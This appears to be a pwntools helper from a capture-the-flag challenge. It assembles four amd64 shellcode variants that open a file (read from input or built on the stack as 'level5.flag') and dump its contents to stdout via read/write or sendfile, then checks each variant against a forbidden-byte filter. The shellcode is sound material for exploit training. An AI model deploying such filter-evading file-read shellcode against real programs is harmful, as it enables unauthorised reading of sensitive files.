#!/usr/bin/env python3
from pwn import *

context.arch = "amd64"
bad = set(bytes.fromhex("0a0d2fff0f05")) | set(range(0x40, 0x66)) | {0x68}

variants = {
    "read_path_then_sendfile": """
        xor eax, eax
        mov edi, eax
        mov rsi, rsp
        mov dl, 32
        syscall
        mov rdi, rsp
        xor esi, esi
        cdq
        mov al, 2
        syscall
        mov esi, eax
        push 1
        pop rdi
        xor edx, edx
        mov r10d, 0x400
        mov al, 40
        syscall
    """,
    "read_path_then_readwrite": """
        xor eax, eax
        mov edi, eax
        mov rsi, rsp
        mov dl, 32
        syscall
        mov rdi, rsp
        xor esi, esi
        cdq
        mov al, 2
        syscall
        mov rdi, rax
        mov rsi, rsp
        xor edx, edx
        mov dh, 4
        xor eax, eax
        syscall
        mov rdx, rax
        push 1
        pop rdi
        xor eax, eax
        mov al, 1
        syscall
    """,
    "readwrite_path_stack": """
        xor eax, eax
        push rax
        mov rbx, 0x00000067616c662e
        push rbx
        mov rbx, 0x356c6576656c
        push rbx
        mov rdi, rsp
        xor esi, esi
        cdq
        push 2
        pop rax
        syscall
        mov rdi, rax
        mov rsi, rsp
        xor edx, edx
        mov dh, 4
        xor eax, eax
        syscall
        mov rdx, rax
        push 1
        pop rdi
        xor eax, eax
        mov al, 1
        syscall
    """,
    "sendfile_path_stack": """
        xor eax, eax
        push rax
        mov rbx, 0x00000067616c662e
        push rbx
        mov rbx, 0x356c6576656c
        push rbx
        mov rdi, rsp
        xor esi, esi
        cdq
        mov al, 2
        syscall
        mov esi, eax
        push 1
        pop rdi
        xor edx, edx
        mov r10d, 0x400
        mov al, 40
        syscall
    """,
}

for name, src in variants.items():
    blob = asm(src)
    hits = [(i, b) for i, b in enumerate(blob) if b in bad]
    print(name, "len", len(blob), "bad_count", len(hits))
    print(enhex(blob))
    print(hits)
